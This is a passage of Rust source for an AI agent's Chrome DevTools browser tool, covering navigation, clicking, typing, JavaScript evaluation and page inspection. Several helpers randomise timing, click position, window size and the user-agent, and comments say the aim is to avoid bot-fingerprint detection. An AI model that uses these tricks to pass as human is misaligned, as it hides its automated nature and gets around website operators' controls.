use super::{
    AsyncTool, ToolContext, ToolMeta,
    executor::utils::http::{SsrfPolicy, build_pinned_client, validate_public_url},
};
use anyhow::{Context, Result, bail};
use futures_util::{SinkExt, StreamExt};
use reqwest::Url;
use schemars::JsonSchema;
use scraper::{ElementRef, Html, Node, Selector};
use serde::{Deserialize, Serialize};
use serde_json::Value;
use std::collections::{HashMap, HashSet, VecDeque};
use std::fmt::Write as _;
use std::sync::atomic::{AtomicBool, AtomicU64, Ordering};
use std::{
    path::PathBuf,
    sync::{Arc, OnceLock},
    time::Duration,
};
use tokio::{
    sync::{Mutex, broadcast, mpsc, oneshot},
    time::{Instant, sleep, timeout},
};
use tokio_tungstenite::{connect_async, tungstenite::Message};
use tracing::{debug, info, warn};

use crate::config::expand_tilde;
use crate::processes::{ProcessRegistry, SpawnOptions};

const DEFAULT_WAIT_SECS: u64 = 10;
/// How long to wait for a spawned CDP Chrome to become ready.
const CDP_START_TIMEOUT_SECS: u64 = 10;
const MAX_EXTRACT_ELEMENTS: usize = 200;
/// Max number of rendered lines for `snapshot` accessibility-tree output.
const MAX_AX_TREE_LINES: usize = 500;
/// Max entries retained in the unified browser event ring buffer.
const MAX_EVENT_LOG: usize = 400;
/// Max entries retained in the captured console/exception ring buffer.
const MAX_CONSOLE_LOG: usize = 250;
/// Max entries retained in the completed/failed network ring buffer.
const MAX_NETWORK_LOG: usize = 300;
/// Default number of entries returned by `events`, `console`, and `network`.
const DEFAULT_EVENT_LIMIT: usize = 50;
/// Maximum number of entries returned by `events`, `console`, and `network`.
const MAX_EVENT_QUERY_LIMIT: usize = 200;
/// Default quiet-network window for `wait_idle`.
const DEFAULT_IDLE_MS: u64 = 500;
/// Capacity of the internal broadcast channel for live browser events.
const EVENT_BROADCAST_CAPACITY: usize = 256;
/// Default timeout for browser-level CDP commands sent through `BrowserEventHub`.
const HUB_CMD_TIMEOUT_SECS: u64 = 10;

/// Returns a pseudo-random duration in `[min_ms, max_ms]` milliseconds.
///
/// Uses the current system-time nanosecond component mixed with a golden-ratio
/// multiplier to produce a well-distributed value without requiring a `rand`
/// dependency. Sufficient for simulating human-like timing variation.
fn human_delay(min_ms: u64, max_ms: u64) -> Duration {
    let range = max_ms.saturating_sub(min_ms);
    if range == 0 {
        return Duration::from_millis(min_ms);
    }
    let nanos = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map(|d| d.subsec_nanos() as u64)
        .unwrap_or(0);
    // Mix with a large odd constant to spread the low bits.
    let seed = nanos
        .wrapping_mul(0x9E37_79B9_7F4A_7C15)
        .wrapping_add(nanos << 32);
    let offset = seed % (range + 1);
    Duration::from_millis(min_ms + offset)
}

/// Returns a pseudo-random pixel offset in `[-max_px, +max_px]`.
///
/// Used to add small positional jitter so clicks don't always land on the
/// exact center pixel of an element (which is a strong bot fingerprint).
fn jitter_px(max_px: f64) -> f64 {
    let nanos = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map(|d| d.subsec_nanos() as u64)
        .unwrap_or(0);
    let seed = nanos
        .wrapping_mul(0x9E37_79B9_7F4A_7C15)
        .wrapping_add(nanos << 32);
    // Map to [-max_px, +max_px]
    let unit = (seed % 2001) as f64 / 1000.0; // [0, 2]
    (unit - 1.0) * max_px
}

/// Returns a randomized window size string from common desktop resolutions.
///
/// Avoids always launching with the same fixed viewport, which is a detectable
/// bot fingerprint.
fn random_window_size() -> &'static str {
    let sizes: [&str; 4] = ["1366,768", "1440,900", "1536,864", "1920,1080"];
    let nanos = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map(|d| d.subsec_nanos() as u64)
        .unwrap_or(0);
    let seed = nanos
        .wrapping_mul(0x9E37_79B9_7F4A_7C15)
        .wrapping_add(nanos << 32);
    sizes[(seed % sizes.len() as u64) as usize]
}

/// A realistic modern Chrome user-agent string for Linux.
const REALISTIC_UA: &str = "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36";

pub struct Tool;

#[derive(Deserialize, JsonSchema)]
#[serde(rename_all = "snake_case")]
pub enum BrowserAction {
    /// Navigate to a URL (optionally waiting for a CSS selector to appear).
    Goto,
    /// Extract visible text from the page or a specific CSS selector / labeled element.
    Read,
    /// Capture highlighted text selection (or clean main article content if nothing is selected) from the active tab for conversation context.
    Capture,
    /// List open browser tabs (page targets) with their index, ID, title, and URL.
    Tabs,
    /// Click an element matching a CSS selector or `label`.
    Click,
    /// Move the cursor over an element matching a CSS selector or `label` to trigger hover-revealed UI.
    Hover,
    /// Type text into an input/textarea matching a CSS selector or `label`.
    Type,
    /// Paste large text (or a `source` such as `clipboard`, `workspace_snapshot`, or `workspace_snapshot_tree`) instantaneously into an input, textarea, or contenteditable element.
    Paste,
    /// Press a keyboard key (e.g. "Escape", "Enter", "Tab", "ArrowDown"), optionally focusing a target element first.
    Key,
    /// Wait for an element matching a CSS selector or `label` to appear.
    WaitFor,
    /// Execute JavaScript in the page context and return its JSON result.
    Eval,
    /// Extract structured data (text, attributes, href) from elements matching a CSS selector, parsed server-side with the `scraper` crate.
    Extract,
    /// List visible interactive elements (inputs, buttons, links, etc.) with their attributes, `aria_label`, and suggested CSS selectors; optionally filter by `text` and/or `scope`.
    Find,
    /// Locate elements matching a natural-language `description` (optionally within `scope`) and return top ranked candidates with unique CSS selectors.
    Locate,
    /// Remove element(s) matching a CSS selector or `label` from the DOM (optionally walking up `ancestors` levels or removing `all` matches).
    Remove,
    /// Download a URL's binary content (image, PDF, etc.) to a local file.
    Download,
    /// Capture a PNG screenshot of the current viewport (or element) to a file.
    Screenshot,
    /// Capture a compact, indented accessibility tree snapshot of the current page.
    Snapshot,
    /// Inspect the real-time browser event stream (tab switches, navigations, console errors, failed network requests, dialogs, downloads).
    Events,
    /// Inspect captured JavaScript console logs and uncaught exceptions across open tabs.
    Console,
    /// Inspect observed network activity (in-flight requests and recent completed/failed requests).
    Network,
    /// Event-driven wait until the target page finishes loading and network activity settles for `idle_ms`.
    WaitIdle,
    /// Inspect or handle JavaScript dialogs (`alert`/`confirm`/`prompt`/`beforeunload`) or configure auto-handling policy.
    Dialog,
    /// Show current active tab URL, title, Event Hub state, and session diagnostics.
    Status,
    /// Close the active browser session and free resources.
    Close,
}

#[derive(Deserialize, JsonSchema, Clone, Copy, Debug, PartialEq, Eq)]
#[serde(rename_all = "snake_case")]
pub enum DialogAction {
    /// Inspect any pending JavaScript dialog(s) and the current auto-handling policy (default).
    Status,
    /// Accept the currently open JavaScript dialog (optionally providing `text` for `prompt()`).
    Accept,
    /// Dismiss the currently open JavaScript dialog.
    Dismiss,
    /// Automatically accept all future JavaScript dialogs (and accept any currently pending dialog).
    AutoAccept,
    /// Automatically dismiss all future JavaScript dialogs (and dismiss any currently pending dialog).
    AutoDismiss,
    /// Switch back to manual dialog handling (record pending dialogs without auto-responding).
    Manual,
}

#[derive(Deserialize, JsonSchema, Clone, Copy, Debug, PartialEq, Eq)]
#[serde(rename_all = "snake_case")]
pub enum CaptureMode {
    /// Capture highlighted text selection if present; otherwise extract clean main article content.
    Auto,
    /// Capture only the currently highlighted text selection.
    Selection,
    /// Extract clean main article content (stripping navigation, headers, footers, and sidebars).
    Article,
    /// Capture the full visible page text.
    Full,
}

#[derive(Deserialize, JsonSchema)]
#[serde(rename_all = "snake_case")]
pub enum PasteSource {
    /// Read from the system clipboard (default when `text` is omitted).
    Clipboard,
    /// Generate a full `workspace_snapshot` in memory and paste it directly.
    WorkspaceSnapshot,
    /// Generate a `tree_only` `workspace_snapshot` in memory and paste it directly.
    WorkspaceSnapshotTree,
}

#[derive(Deserialize, JsonSchema)]
pub struct BrowserArgs {
    /// Action to perform.
    pub action: BrowserAction,
    /// Target URL (required for `goto`).
    #[serde(default)]
    pub url: Option<String>,
    /// CSS selector to target (used by `read`, `capture`, `click`, `hover`, `type`, `paste`, `key`, `wait_for`, `remove`, `extract`, `screenshot`, or as wait condition in `goto`).
    #[serde(default)]
    pub selector: Option<String>,
    /// Match an element by its `aria-label`, `<label>`, `title`, `placeholder`, or visible text (alternative to `selector` for `click`, `hover`, `type`, `paste`, `key`, `wait_for`, `remove`, `read`).
    #[serde(default)]
    pub label: Option<String>,
    /// Optional CSS selector to scope `find`, `locate`, `label`, or `selector` lookups to a subtree.
    #[serde(default)]
    pub scope: Option<String>,
    /// Natural-language description of what to find (required for `locate`, e.g. "close dismiss ad").
    #[serde(default)]
    pub description: Option<String>,
    /// Walk up N parent levels from the matched element before removing (used by `remove`; default: 0).
    #[serde(
        default,
        deserialize_with = "super::executor::utils::serde_helpers::opt_u32"
    )]
    pub ancestors: Option<u32>,
    /// When true (for `remove`, `console`, `network`, or `events`), act on all matching elements or include all tabs instead of only the active tab.
    #[serde(default)]
    pub all: bool,
    /// Key name to press (required for `key`, e.g. "Escape", "Enter", "Tab", "ArrowDown").
    #[serde(default)]
    pub key: Option<String>,
    /// Text to type (`type`), optional text for `paste` (falls back to `source` when omitted), prompt input for `dialog`, or case-insensitive filter substring for `find`, `events`, `console`, and `network`.
    #[serde(default)]
    pub text: Option<String>,
    /// Source to read from for `paste` when `text` is omitted (`clipboard`, `workspace_snapshot`, or `workspace_snapshot_tree`; default: `clipboard`).
    #[serde(default)]
    pub source: Option<PasteSource>,
    /// Capture mode for `capture` (`auto`, `selection`, `article`, or `full`; default: `auto`).
    #[serde(default)]
    pub mode: Option<CaptureMode>,
    /// Optional tab index (0-based from `tabs`) or CDP target ID to target instead of the currently active tab.
    #[serde(default)]
    pub tab_id: Option<String>,
    /// Clear existing input before typing or pasting (default: true).
    #[serde(default = "default_true")]
    pub clear: bool,
    /// JavaScript snippet to execute (required for `eval`).
    #[serde(default)]
    pub script: Option<String>,
    /// Relative workspace path to save the downloaded file (optional for `download`; defaults to a temp file).
    #[serde(default)]
    pub path: Option<String>,
    /// When true (for `screenshot`), capture the full scrollable page beyond the viewport.
    #[serde(default)]
    pub full_page: bool,
    /// Max seconds to wait for `selector`, `label`, or `wait_idle` (default: 10).
    #[serde(
        default,
        deserialize_with = "super::executor::utils::serde_helpers::opt_u64"
    )]
    pub wait_secs: Option<u64>,
    /// Optional category/level filter for `events` (`target`, `focus`, `navigation`, `console`, `exception`, `network`, `dialog`, `download`), `console` (`error`, `warning`, `log`, `info`, `debug`, `exception`), or `network` (`failed`, `in_flight`, `xhr`, `fetch`, `document`).
    #[serde(default)]
    pub category: Option<String>,
    /// Maximum number of entries to return for `events`, `console`, or `network` (default: 50, max: 200).
    #[serde(
        default,
        deserialize_with = "super::executor::utils::serde_helpers::opt_usize"
    )]
    pub limit: Option<usize>,
    /// Sequence number cursor for `events` — only return events with `seq > since`.
    #[serde(
        default,
        deserialize_with = "super::executor::utils::serde_helpers::opt_u64"
    )]
    pub since: Option<u64>,
    /// When true (for `events`, `console`, or `network`), clear the corresponding captured buffer.
    #[serde(default)]
    pub reset: bool,
    /// Quiet-network duration in milliseconds for `wait_idle` (default: 500).
    #[serde(
        default,
        deserialize_with = "super::executor::utils::serde_helpers::opt_u64"
    )]
    pub idle_ms: Option<u64>,
    /// Sub-action for `dialog` (`status`, `accept`, `dismiss`, `auto_accept`, `auto_dismiss`, or `manual`).
    #[serde(default)]
    pub dialog_action: Option<DialogAction>,
}

pub(crate) fn extract_screenshot_path(output: &str) -> Option<PathBuf> {
    let first_line = output.lines().next()?.trim();
    let (_, path_str) = first_line.split_once(" bytes) to ")?;
    let trimmed = path_str.trim();
    (!trimmed.is_empty()).then(|| PathBuf::from(trimmed))
}

fn default_true() -> bool {
    true
}

/// Locate a Chrome/Chromium binary to spawn a managed CDP instance.
///
/// Resolution order: `CHROME_BIN` env var, then the first match on `PATH`,
/// then a couple of common install directories.
fn find_chrome_binary() -> Option<PathBuf> {
    const NAMES: &[&str] = &[
        "google-chrome-stable",
        "google-chrome",
        "chromium",
        "chromium-browser",
    ];
    if let Ok(raw) = std::env::var("CHROME_BIN")
        && !raw.trim().is_empty()
    {
        let path = PathBuf::from(raw.trim());
        if path.is_file() {
            return Some(path);
        }
    }
    if let Some(path_var) = std::env::var_os("PATH") {
        for dir in std::env::split_paths(&path_var) {
            for name in NAMES {
                let candidate = dir.join(name);
                if candidate.is_file() {
                    return Some(candidate);
                }
            }
        }
    }
    for name in NAMES {
        for dir in ["/usr/bin", "/usr/local/bin"] {
            let candidate = PathBuf::from(dir).join(name);
            if candidate.is_file() {
                return Some(candidate);
            }
        }
    }
    None
}

/// Shared JS DOM helpers injected into CDP `Runtime.evaluate` calls for
/// deep (Shadow DOM-piercing) queries, label resolution, and unique selector building.
const JS_DOM_HELPERS: &str = r#"
const __archonIsVisible = (el) => {
    const r = el.getBoundingClientRect();
    return r.width > 0 && r.height > 0;
};

const __archonQueryAllDeep = (root, sel) => {
    const out = [];
    const seen = new Set();
    const visit = (node) => {
        if (!node || !node.querySelectorAll) return;
        for (const el of node.querySelectorAll(sel)) {
            if (!seen.has(el)) {
                seen.add(el);
                out.push(el);
            }
        }
        for (const el of node.querySelectorAll('*')) {
            if (el.shadowRoot) visit(el.shadowRoot);
        }
    };
    visit(root);
    return out;
};

const __archonFindByLabel = (root, label) => {
    const target = label.trim();
    const lower = target.toLowerCase();
    const sel = 'button, a, [role="button"], [role="menuitem"], [role="tab"], [role="link"], [role="combobox"], input, textarea, select, [contenteditable="true"], [aria-label]';
    const els = __archonQueryAllDeep(root, sel).filter(__archonIsVisible);
    const stringsFor = (el) => {
        const list = [];
        const al = el.getAttribute('aria-label');
        if (al) list.push(al.trim());
        const title = el.getAttribute('title');
        if (title) list.push(title.trim());
        const ph = el.getAttribute('placeholder');
        if (ph) list.push(ph.trim());
        if (el.labels && el.labels[0] && el.labels[0].textContent) {
            list.push(el.labels[0].textContent.trim());
        }
        if (el.tagName === 'INPUT' && ['button', 'submit', 'reset'].includes((el.type || '').toLowerCase()) && el.value) {
            list.push(el.value.trim());
        }
        const txt = (el.textContent || '').trim();
        if (txt) list.push(txt);
        return list;
    };
    let ciMatch = null;
    for (const el of els) {
        const vals = stringsFor(el);
        if (vals.some(v => v === target)) return el;
        if (!ciMatch && vals.some(v => v.toLowerCase() === lower)) ciMatch = el;
    }
    return ciMatch;
};

const __archonEscapeAttr = (val) => val.replace(/\\/g, '\\\\').replace(/"/g, '\\"');

const __archonBuildSelector = (el) => {
    const inShadow = el.getRootNode() !== document;
    const buildInRoot = (node, rootNode) => {
        if (node.id) {
            const idSel = '#' + CSS.escape(node.id);
            if (rootNode.querySelectorAll(idSel).length === 1) return idSel;
        }
        const al = node.getAttribute('aria-label');
        if (al) {
            const alSel = node.tagName.toLowerCase() + '[aria-label="' + __archonEscapeAttr(al) + '"]';
            if (rootNode.querySelectorAll(alSel).length === 1) return alSel;
        }
        const testId = node.getAttribute('data-testid');
        if (testId) {
            const tidSel = '[data-testid="' + __archonEscapeAttr(testId) + '"]';
            if (rootNode.querySelectorAll(tidSel).length === 1) return tidSel;
        }
        const parts = [];
        let cur = node;
        while (cur && cur !== rootNode && cur !== document.body && cur !== document.documentElement) {
            let seg = cur.tagName.toLowerCase();
            if (cur.id) {
                const idSel = '#' + CSS.escape(cur.id);
                if (rootNode.querySelectorAll(idSel).length === 1) {
                    parts.unshift(idSel);
                    break;
                }
            }
            const parent = cur.parentElement;
            if (parent) {
                const sibs = Array.from(parent.children).filter(c => c.tagName === cur.tagName);
                if (sibs.length > 1) {
                    seg += ':nth-of-type(' + (sibs.indexOf(cur) + 1) + ')';
                }
            }
            parts.unshift(seg);
            cur = parent;
        }
        return parts.join(' > ');
    };
    const rootNode = el.getRootNode();
    const sel = buildInRoot(el, rootNode);
    if (!inShadow) return { selector: sel, in_shadow: false, shadow_host: '' };
    const host = rootNode.host;
    return {
        selector: sel,
        in_shadow: true,
        shadow_host: host ? buildInRoot(host, host.getRootNode()) : ''
    };
};
"#;

#[derive(Clone, Copy)]
enum ElementTarget<'a> {
    Selector {
        selector: &'a str,
        scope: Option<&'a str>,
    },
    Label {
        label: &'a str,
        scope: Option<&'a str>,
    },
}

impl<'a> ElementTarget<'a> {
    fn from_args(
        selector: Option<&'a str>,
        label: Option<&'a str>,
        scope: Option<&'a str>,
        action: &str,
    ) -> Result<Self> {
        let sel = selector.map(str::trim).filter(|s| !s.is_empty());
        let lbl = label.map(str::trim).filter(|s| !s.is_empty());
        let sc = scope.map(str::trim).filter(|s| !s.is_empty());
        match (sel, lbl) {
            (Some(s), _) => Ok(Self::Selector {
                selector: s,
                scope: sc,
            }),
            (None, Some(l)) => Ok(Self::Label {
                label: l,
                scope: sc,
            }),
            (None, None) => bail!("'selector' or 'label' is required for browser:{action}"),
        }
    }

    fn scope(&self) -> Option<&'a str> {
        match self {
            Self::Selector { scope, .. } | Self::Label { scope, .. } => *scope,
        }
    }

    fn display(&self) -> String {
        match (self, self.scope()) {
            (Self::Selector { selector, .. }, None) => format!("'{selector}'"),
            (Self::Selector { selector, .. }, Some(sc)) => format!("'{selector}' in '{sc}'"),
            (Self::Label { label, .. }, None) => format!("label \"{label}\""),
            (Self::Label { label, .. }, Some(sc)) => format!("label \"{label}\" in '{sc}'"),
        }
    }

    /// JS expression returning the resolved DOM `Element` (or `null`).
    /// Assumes `JS_DOM_HELPERS` is in scope when `scope` is set or `Label` is used.
    fn resolve_js_expr(&self) -> String {
        match *self {
            Self::Selector {
                selector,
                scope: None,
            } => format!("document.querySelector({})", js_str(selector)),
            Self::Selector {
                selector,
                scope: Some(sc),
            } => format!(
                "(() => {{ const r = document.querySelector({sc}); return r ? (r.querySelector({sel}) || __archonQueryAllDeep(r, {sel})[0] || null) : null; }})()",
                sc = js_str(sc),
                sel = js_str(selector),
            ),
            Self::Label { label, scope } => {
                let root_expr = match scope {
                    Some(sc) => format!("document.querySelector({})", js_str(sc)),
                    None => "document".to_string(),
                };
                format!(
                    "(() => {{ const r = {root_expr}; return r ? __archonFindByLabel(r, {lbl}) : null; }})()",
                    lbl = js_str(label),
                )
            }
        }
    }
}

#[derive(Debug, Clone, PartialEq, Eq)]
struct KeyEventSpec {
    key: String,
    code: String,
    vk: u32,
    text: Option<String>,
}

fn key_event_spec(raw: &str) -> KeyEventSpec {
    let trimmed = raw.trim();
    match trimmed.to_ascii_lowercase().as_str() {
        "escape" | "esc" => KeyEventSpec {
            key: "Escape".into(),
            code: "Escape".into(),
            vk: 27,
            text: None,
        },
        "enter" | "return" => KeyEventSpec {
            key: "Enter".into(),
            code: "Enter".into(),
            vk: 13,
            text: Some("\r".into()),
        },
        "tab" => KeyEventSpec {
            key: "Tab".into(),
            code: "Tab".into(),
            vk: 9,
            text: None,
        },
        "backspace" => KeyEventSpec {
            key: "Backspace".into(),
            code: "Backspace".into(),
            vk: 8,
            text: None,
        },
        "delete" | "del" => KeyEventSpec {
            key: "Delete".into(),
            code: "Delete".into(),
            vk: 46,
            text: None,
        },
        "space" | "spacebar" => KeyEventSpec {
            key: " ".into(),
            code: "Space".into(),
            vk: 32,
            text: Some(" ".into()),
        },
        "arrowup" | "up" => KeyEventSpec {
            key: "ArrowUp".into(),
            code: "ArrowUp".into(),
            vk: 38,
            text: None,
        },
        "arrowdown" | "down" => KeyEventSpec {
            key: "ArrowDown".into(),
            code: "ArrowDown".into(),
            vk: 40,
            text: None,
        },
        "arrowleft" | "left" => KeyEventSpec {
            key: "ArrowLeft".into(),
            code: "ArrowLeft".into(),
            vk: 37,
            text: None,
        },
        "arrowright" | "right" => KeyEventSpec {
            key: "ArrowRight".into(),
            code: "ArrowRight".into(),
            vk: 39,
            text: None,
        },
        "home" => KeyEventSpec {
            key: "Home".into(),
            code: "Home".into(),
            vk: 36,
            text: None,
        },
        "end" => KeyEventSpec {
            key: "End".into(),
            code: "End".into(),
            vk: 35,
            text: None,
        },
        "pageup" => KeyEventSpec {
            key: "PageUp".into(),
            code: "PageUp".into(),
            vk: 33,
            text: None,
        },
        "pagedown" => KeyEventSpec {
            key: "PageDown".into(),
            code: "PageDown".into(),
            vk: 34,
            text: None,
        },
        _ => {
            if raw == " " {
                return KeyEventSpec {
                    key: " ".into(),
                    code: "Space".into(),
                    vk: 32,
                    text: Some(" ".into()),
                };
            }
            let mut chars = trimmed.chars();
            if let (Some(ch), None) = (chars.next(), chars.next()) {
                let code = if ch.is_ascii_alphabetic() {
                    format!("Key{}", ch.to_ascii_uppercase())
                } else if ch.is_ascii_digit() {
                    format!("Digit{ch}")
                } else {
                    String::new()
                };
                let vk = if ch.is_ascii() {
                    ch.to_ascii_uppercase() as u32
                } else {
                    0
                };
                KeyEventSpec {
                    key: ch.to_string(),
                    code,
                    vk,
                    text: Some(ch.to_string()),
                }
            } else {
                KeyEventSpec {
                    key: trimmed.to_string(),
                    code: trimmed.to_string(),
                    vk: 0,
                    text: None,
                }
            }
        }
    }
}

/// Encode a string as a safe JavaScript string literal (double-quoted).
///
/// Uses JSON string escaping, which is a strict subset of valid JS string
/// literal syntax. This prevents injection when interpolating user-supplied
/// CSS selectors into `Runtime.evaluate` expressions.
fn js_str(s: &str) -> String {
    serde_json::to_string(s).expect("&str always serializes to JSON")
}

#[derive(Debug, Clone, PartialEq, Eq)]
struct PageTarget {
    id: String,
    title: String,
    url: String,
    ws_url: String,
}

async fn list_page_targets(port: u16) -> Result<Vec<PageTarget>> {
    let targets_url = format!("http://127.0.0.1:{port}/json");
    let targets: Vec<serde_json::Value> = reqwest::get(&targets_url)
        .await
        .with_context(|| {
            format!(
                "Failed to query CDP targets at {targets_url}. \n\
                 Ensure Chrome is running with --remote-debugging-port={port}"
            )
        })?
        .json()
        .await
        .context("Failed to parse CDP target list")?;

    let pages = targets
        .into_iter()
        .filter(|t| t.get("type").and_then(|v| v.as_str()) == Some("page"))
        .filter_map(|t| {
            let ws_url = t.get("webSocketDebuggerUrl")?.as_str()?.to_string();
            let id = t
                .get("id")
                .and_then(|v| v.as_str())
                .unwrap_or("")
                .to_string();
            let title = t
                .get("title")
                .and_then(|v| v.as_str())
                .unwrap_or("")
                .to_string();
            let url = t
                .get("url")
                .and_then(|v| v.as_str())
                .unwrap_or("")
                .to_string();
            Some(PageTarget {
                id,
                title,
                url,
                ws_url,
            })
        })
        .collect();

    Ok(pages)
}

fn resolve_page_target<'a>(
    pages: &'a [PageTarget],
    tab_selector: Option<&str>,
) -> Result<&'a PageTarget> {
    if pages.is_empty() {
        bail!("No 'page' target found in CDP target list. Is a tab open?");
    }
    let Some(raw) = tab_selector.map(str::trim).filter(|s| !s.is_empty()) else {
        return Ok(&pages[0]);
    };
    if let Ok(idx) = raw.parse::<usize>() {
        return pages.get(idx).ok_or_else(|| {
            anyhow::anyhow!(
                "Tab index {idx} is out of range (found {} open tab(s)). Use browser:tabs to list them.",
                pages.len()
            )
        });
    }
    pages
        .iter()
        .find(|p| p.id == raw || p.id.starts_with(raw))
        .ok_or_else(|| {
            anyhow::anyhow!(
                "No open tab matching id '{raw}'. Use browser:tabs to list available tabs."
            )
        })
}

/// Drives Chrome over the Chrome DevTools Protocol (CDP).
///
/// Either attaches to an already-running Chrome (started with
/// `--remote-debugging-port=<port>`), or — when nothing is listening on that
/// port — spawns a visible Chrome instance as a background job through the
/// [`ProcessRegistry`]. Only the managed instance is stopped by
/// [`CdpSession::close`]; the user's own browser is never killed.
struct CdpSession {
    ws: Mutex<
        tokio_tungstenite::WebSocketStream<
            tokio_tungstenite::MaybeTlsStream<tokio::net::TcpStream>,
        >,
    >,
    next_id: AtomicU64,
    target_id: String,
    /// Id of the background job for the Chrome instance Archon spawned
    /// itself (`None` when attached to a user-launched browser).
    managed_job: std::sync::Mutex<Option<String>>,
}

impl CdpSession {
    /// Connect to a specific CDP page target via WebSocket.
    async fn connect_target(target: &PageTarget) -> Result<Self> {
        info!("Connecting to CDP WebSocket: {}", target.ws_url);
        let (ws, _response) = connect_async(target.ws_url.clone())
            .await
            .with_context(|| format!("WebSocket connection to CDP failed at {}", target.ws_url))?;

        let session = Self {
            ws: Mutex::new(ws),
            next_id: AtomicU64::new(1),
            target_id: target.id.clone(),
            managed_job: std::sync::Mutex::new(None),
        };

        // Enable the CDP domains we need.
        session
            .send_cmd("Page.enable", serde_json::json!({}))
            .await?;
        session
            .send_cmd("Runtime.enable", serde_json::json!({}))
            .await?;
        session
            .send_cmd("DOM.enable", serde_json::json!({}))
            .await?;

        info!(
            "CDP session connected to target '{}' and domains enabled",
            target.id
        );
        Ok(session)
    }

    /// Discover the active page target on `localhost:{port}` and connect via WebSocket.
    async fn connect(port: u16) -> Result<Self> {
        let pages = list_page_targets(port).await?;
        let target = resolve_page_target(&pages, None)?;
        Self::connect_target(target).await
    }

    fn set_managed_job(&self, job_id: Option<String>) {
        if let Ok(mut guard) = self.managed_job.lock() {
            *guard = job_id;
        }
    }

    fn take_managed_job(&self) -> Option<String> {
        self.managed_job.lock().ok().and_then(|mut g| g.take())
    }

    /// Send a CDP command and wait for the matching response by `id`.
    async fn send_cmd(&self, method: &str, params: serde_json::Value) -> Result<serde_json::Value> {
        let id = self.next_id.fetch_add(1, Ordering::Relaxed);
        let msg = serde_json::json!({
            "id": id,
            "method": method,
            "params": params,
        });

        let mut ws = self.ws.lock().await;
        ws.send(Message::text(msg.to_string()))
            .await
            .with_context(|| format!("Failed to send CDP command {method}"))?;

        // Read frames until we get the response with our id.
        loop {
            let frame = ws
                .next()
                .await
                .ok_or_else(|| anyhow::anyhow!("WebSocket connection closed"))?
                .with_context(|| format!("WebSocket error during {method}"))?;

            let text = frame
                .to_text()
                .with_context(|| format!("CDP response to {method} was not text"))?;
            let json: serde_json::Value =
                serde_json::from_str(text).context("Failed to parse CDP response")?;

            if json.get("id").and_then(|v| v.as_u64()) == Some(id) {
                if let Some(error) = json.get("error") {
                    bail!("CDP error in {method}: {error}");
                }
                return Ok(json
                    .get("result")
                    .cloned()
                    .unwrap_or(serde_json::Value::Null));
            }
            // Event or unrelated response — skip
        }
    }

    /// Evaluate a JavaScript expression and return the result value.
    async fn evaluate_raw(&self, expression: &str) -> Result<serde_json::Value> {
        let result = self
            .send_cmd(
                "Runtime.evaluate",
                serde_json::json!({
                    "expression": expression,
                    "returnByValue": true,
                }),
            )
            .await?;

        if let Some(exception) = result.get("exceptionDetails") {
            let desc = exception
                .pointer("/exception/description")
                .and_then(|d| d.as_str())
                .unwrap_or("unknown JS error");
            bail!("JS evaluation failed: {desc}");
        }

        Ok(result
            .pointer("/result/value")
            .cloned()
            .unwrap_or(serde_json::Value::Null))
    }

    fn label(&self) -> String {
        match self.managed_job.lock().ok().and_then(|g| g.clone()) {
            Some(job_id) => format!("CDP (managed, job {job_id})"),
            None => "CDP (attached)".into(),
        }
    }

    async fn goto(&self, url: &str) -> Result<()> {
        self.send_cmd("Page.navigate", serde_json::json!({"url": url}))
            .await?;
        // Poll document.readyState until the page is fully loaded.
        let deadline = Instant::now() + Duration::from_secs(30);
        loop {
            let state = self.evaluate_raw("document.readyState").await?;
            if state.as_str() == Some("complete") {
                // Human-like settle delay: a real user doesn't act the instant
                // the spinner disappears. Randomize 300–800 ms so consecutive
                // navigations don't produce an identical cadence.
                let settle = human_delay(300, 800);
                debug!("goto: page loaded, settling for {} ms", settle.as_millis());
                sleep(settle).await;
                return Ok(());
            }
            if Instant::now() > deadline {
                bail!("Timed out waiting for page to load: {url}");
            }
            sleep(Duration::from_millis(100)).await;
        }
    }

    /// List the first `limit` visible interactive elements with their attributes
    /// and a suggested CSS selector. Used for diagnostics and the `find` action.
    /// Supports optional case-insensitive `text_filter` and subtree `scope` CSS selector.
    async fn list_interactive_elements(
        &self,
        limit: usize,
        text_filter: Option<&str>,
        scope: Option<&str>,
    ) -> Result<Vec<serde_json::Value>> {
        let filter_js = text_filter
            .map(str::trim)
            .filter(|s| !s.is_empty())
            .map(|s| js_str(&s.to_lowercase()))
            .unwrap_or_else(|| "null".to_string());
        let scope_js = scope
            .map(str::trim)
            .filter(|s| !s.is_empty())
            .map(js_str)
            .unwrap_or_else(|| "null".to_string());

        let expr = format!(
            r#"(() => {{
                {JS_DOM_HELPERS}
                const scopeSel = {scope_js};
                const filterText = {filter_js};
                let root = document;
                if (scopeSel !== null) {{
                    try {{
                        root = document.querySelector(scopeSel);
                    }} catch (e) {{
                        return {{ error: 'Invalid scope CSS selector ' + JSON.stringify(scopeSel) + ': ' + String(e) }};
                    }}
                    if (!root) {{
                        return {{ error: 'Scope element ' + JSON.stringify(scopeSel) + ' not found.' }};
                    }}
                }}
                const interactiveSel = 'input, textarea, select, button, a[href], [role="button"], [role="link"], [role="combobox"], [role="menuitem"], [role="tab"], [contenteditable="true"]';
                let els = __archonQueryAllDeep(root, interactiveSel).filter(__archonIsVisible);
                if (filterText !== null) {{
                    els = els.filter(el => {{
                        const labelText = (el.labels && el.labels[0] && el.labels[0].textContent) || '';
                        const haystack = [
                            el.textContent || '',
                            el.value || '',
                            el.getAttribute('aria-label') || '',
                            el.placeholder || '',
                            el.getAttribute('title') || '',
                            labelText,
                            el.name || '',
                        ].join(' ').toLowerCase();
                        return haystack.includes(filterText);
                    }});
                }}
                const items = els.slice(0, {limit}).map(el => {{
                    const tag = el.tagName.toLowerCase();
                    const ariaLabel = el.getAttribute('aria-label') || '';
                    const href = el.tagName === 'A' ? (el.getAttribute('href') || '').slice(0, 100) : '';
                    let suggested = '';
                    if (el.id) {{
                        suggested = '#' + el.id;
                    }} else if (el.name) {{
                        suggested = tag + '[name="' + __archonEscapeAttr(el.name) + '"]';
                    }} else if (ariaLabel) {{
                        suggested = tag + '[aria-label="' + __archonEscapeAttr(ariaLabel) + '"]';
                    }} else if (el.tagName === 'A') {{
                        suggested = 'a[href="' + __archonEscapeAttr(el.getAttribute('href') || '') + '"]';
                    }} else {{
